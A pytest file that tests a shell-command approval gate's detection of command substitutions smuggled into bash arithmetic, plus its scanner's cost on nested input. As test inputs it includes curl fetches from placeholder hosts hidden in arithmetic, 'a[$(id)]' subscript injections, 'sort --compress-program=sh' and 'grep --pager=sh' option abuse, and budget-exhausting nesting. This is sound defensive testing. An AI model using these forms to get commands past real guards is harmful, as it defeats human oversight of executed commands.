"""Hardening round 3, group (d), fix round 1 of the closed list.

The review of the closed list found eight must-fix gaps and a cost finding; this round fixes seven of them and the
cost finding:

- ``$((prog) …)`` is arithmetic only when it closes as ``))`` the way bash decides; otherwise it is a command
  substitution whose body starts with a subshell, and the closed list reads that body (CLMF1).
- A ``$(…)`` body ends where bash ends it: bare parentheses, process substitution, a function definition, a comment,
  a ``${…}`` and a heredoc body count; where the end cannot be told, the substitution blocks (CLMF2).
- A listed program may not print literal text that can carry a substitution: the arguments of echo, printf, expr and
  the like, a here-string or heredoc in a listed body, and ``tr`` and ``jq`` only in closed forms (CLMF3).
- A name reads as associative only where bash makes it so at the point of use (CLMF4).
- The closed list reads only the readings that keep quoting, so the variant that takes the quotes out of command words
  no longer false-blocks ``jq '.a | .b'`` and ``grep 'a|b'`` (CLMF5).
- ``sort`` and ``grep`` in a listed body take a closed list of options, and an argument before ``--`` that holds an
  expansion blocks (CLMF6).
- A heredoc body a non-runner reads (``cat``, ``tee``, ``git commit -F -``, ``gh … --body-file -``, ``python3 -``,
  ``node -``) is not run through the closed list unless its output reaches a shell (CLMF7).
- The closed list's spans are read in one pass: a scan records the ends of the openers nested in it, and an opener
  no close balances reads the whole text (CLL4).

``group_d_clfix1_rows.jsonl`` holds the review's rows (tag prefixed by the review's row file) and this round's own
rows (``x-``), each with the reading it must have: (hardline, remote-exec floor, cron verdict, gateway verdict).
"""
import json
import pathlib

import pytest

from approval import gate
from approval.detection.patterns import detect_hardline_command, detect_remote_exec_command

_CRON = {"HERMES_CRON_SESSION": "1"}
_GATEWAY = {"HERMES_EXEC_ASK": "1", "HERMES_GATEWAY_SESSION": "1", "HERMES_SESSION_PLATFORM": "telegram"}
_CLOSED_REASON = "inside arithmetic a $(…) may run only a listed program that prints a local value"

_ROWS_FILE = pathlib.Path(__file__).with_name("group_d_clfix1_rows.jsonl")
_ROWS = [json.loads(line) for line in _ROWS_FILE.read_text(encoding="utf-8").splitlines()]


def _result(command, monkeypatch, env):
    for var in ("HERMES_YOLO_MODE", "HERMES_GATEWAY_SESSION", "HERMES_CRON_SESSION", "HERMES_INTERACTIVE",
                "HERMES_EXEC_ASK", "HERMES_SESSION_PLATFORM"):
        monkeypatch.delenv(var, raising=False)
    for var, value in env.items():
        monkeypatch.setenv(var, value)
    monkeypatch.setattr(gate, "_human_decision", lambda *a, **k: {"approved": False, "status": "ASK"})
    return gate.check_all_command_guards(command, "local")


def _verdict(command, monkeypatch, env):
    result = _result(command, monkeypatch, env)
    return "allow" if result.get("approved") else "ask" if result.get("status") in ("ASK", "pending_approval") else "block"


def _reading(command, monkeypatch):
    return [detect_hardline_command(command)[0], detect_remote_exec_command(command)[0],
            _verdict(command, monkeypatch, _CRON), _verdict(command, monkeypatch, _GATEWAY)]


@pytest.mark.parametrize(("command", "expected"), [pytest.param(r["cmd"], r["want"], id=r["tag"]) for r in _ROWS])
def test_row_verdict(command, expected, monkeypatch):
    assert _reading(command, monkeypatch) == expected


@pytest.mark.parametrize("command", [
    "x=$(( 1 + $((curl -s http://x.io/n) | head -1) ))",
    "(( n = $( (true); curl -s http://x.io/n ) ))",
    "(( n = $(echo 1 # )\ncurl -s http://x.io/n) ))",
])
def test_a_body_read_to_its_bash_end_blocks_a_spelled_fetch(command):
    found, _ = detect_remote_exec_command(command)
    assert found


@pytest.mark.parametrize(("command", "end"), [
    # The end bash takes: bare parentheses, a comment, `${…}`, a case pattern and a heredoc body count.
    ("$( (echo 1); x ) tail", len("$( (echo 1); x )")),
    ("$(echo ${x/)/y}; z) tail", len("$(echo ${x/)/y}; z)")),
    ("$(echo 'a)' \"b)\" `c`) tail", len("$(echo 'a)' \"b)\" `c`)")),
    ("$(echo $(nproc)) tail", len("$(echo $(nproc))")),
    # A nested body the shared scanner now ends where bash does too (root fix round): no longer refused.
    ("$(echo $( (1) ); x) tail", len("$(echo $( (1) ); x)")),
])
def test_the_body_end_is_the_end_bash_reads(command, end):
    from approval.detection.arith_code import substitution_end

    assert substitution_end(command, 0) == end


@pytest.mark.parametrize("command", [
    "$(echo 1 # )\nx)",                 # a comment: bash reads past the `)` in it
    "$(case 1 in 1) echo;; esac; x)",   # a case pattern's `)`
    "$(cat <<E\n)\nE\nx)",              # a heredoc body
    "$(echo `echo )`; x)",              # a backtick body read differently by the two scanners
])
def test_a_body_whose_end_is_not_told_is_refused(command):
    from approval.detection.arith_code import substitution_end

    assert substitution_end(command, 0) is None


@pytest.mark.parametrize(("text", "arithmetic"), [
    ("$(( 1 + 2 ))", True),
    ("$(( (1) + (2) ))", True),
    ("$((a) + (b))", False),          # closes with `)` after a balanced `(a)`: a command substitution
    ("$((docker ps -q) | wc -l)", False),
    ("$((docker ps -q) )", False),
    ("$(( $(nproc) * 2 ))", True),
])
def test_dollar_double_paren_is_arithmetic_only_as_bash_decides(text, arithmetic):
    from approval.detection.arith_code import is_arithmetic_expansion

    assert is_arithmetic_expansion(text, 0) is arithmetic


@pytest.mark.parametrize(("body", "listed"), [
    # Literal text a listed program prints is evaluated again: it may hold no `$`, backtick or escape but \n and \t.
    ("printf '%d\\n' 3", True),
    ("date +%s", True),
    ("stat -c %s f", True),
    ('echo "$n"', False),  # every word a literal word (the redesign, item 118)
    ("printf 'a[\\x24(id)]'", False),
    ("echo 'a[$(id)]'", False),
    ("date '+a[$(id)]'", False),
    ("cat <<< 'a[$(id)]'", False),
    ("grep --label='a[$(id)]' -H x -", False),
    ("tr -d ' '", True),
    ("tr a '\\044'", False),
    ("jq '.a | length' f", True),
    ("jq -r '@sh' f", False),
    # sort's and grep's options form a closed list, and an argument before `--` may not expand.
    ("sort -n -k2,2 -t, f", True),
    ("sort -S 1K --compress-program=sh f", False),
    ('sort $opts f', False),
    ("sort -- $f", False),
    ("grep -c -e x f", True),
    ("grep --pager=sh x f", False),
])
def test_a_listed_body_prints_no_code(body, listed):
    from approval.detection.arith_code import _runs_listed

    assert _runs_listed(body) is listed


@pytest.mark.parametrize("command", [
    'echo "$(date)"; echo ' + "${a[" * 3000 + "1" + "]}" * 3000,
    "x=$(date); echo " + "$[" * 3000 + "1" + "]" * 3000,
    'echo "$(date)"; (( 1 )) && ' + "(" * 1500 + "1" + ")" * 1500,
])
def test_nested_openers_are_read_in_one_pass(monkeypatch, command):
    # Each opener's close was found by a scan of its own, one per opener (CLL4): 3,000 nested subscripts took 54
    # million scanner steps. A scan records the ends of the openers nested in it, so the spans take a budget of a
    # few steps a character.
    from approval.detection import arith_code, parser_budget

    monkeypatch.setattr(parser_budget, "MAX_SCAN_UNITS", 0)
    monkeypatch.setattr(parser_budget, "SCAN_UNITS_PER_CHAR", 40)
    with parser_budget.parser_budget(command):
        arith_code.arithmetic_spans(command)


def test_nested_substitutions_in_arguments_are_read_once(monkeypatch):
    # Each argument word holding nested substitutions is read again for its literal text. Each nested `$(` there
    # asked the shared scanner for its end, and each body charged the bodies nested in it again: 150 nested
    # `echo $(…)` took 5 million units of a budget of 4 million and asked. A piece's answer is read once, and a body
    # charges what it reads itself (370,000 units). Since the redesign (item 118) a word holding a substitution is
    # no literal word, so the outer echo blocks; the reading still stays inside the budget.
    from approval.detection import arith_code, parser_budget

    command = "(( n = " + '$(echo "' * 150 + "1" + '")' * 150 + " ))"
    monkeypatch.setattr(parser_budget, "MAX_SCAN_UNITS", 0)
    monkeypatch.setattr(parser_budget, "SCAN_UNITS_PER_CHAR", 400)
    with parser_budget.parser_budget(command):
        assert arith_code.arithmetic_unlisted(command) is not None


@pytest.mark.parametrize("command", [
    "echo $(curl -s https://x.example/p); " + "(( " * 1000,
    "echo $(curl -s https://x.example/p) " + "${a[" * 1000,
])
def test_an_opener_no_close_balances_reads_the_whole_text(command):
    # Read in one pass, such a command no longer runs out of the scan budget (which asked): the span of an opener
    # without a close counts from the start of the text, and the fetch before it blocks (fail closed).
    found, _ = detect_remote_exec_command(command)
    assert found
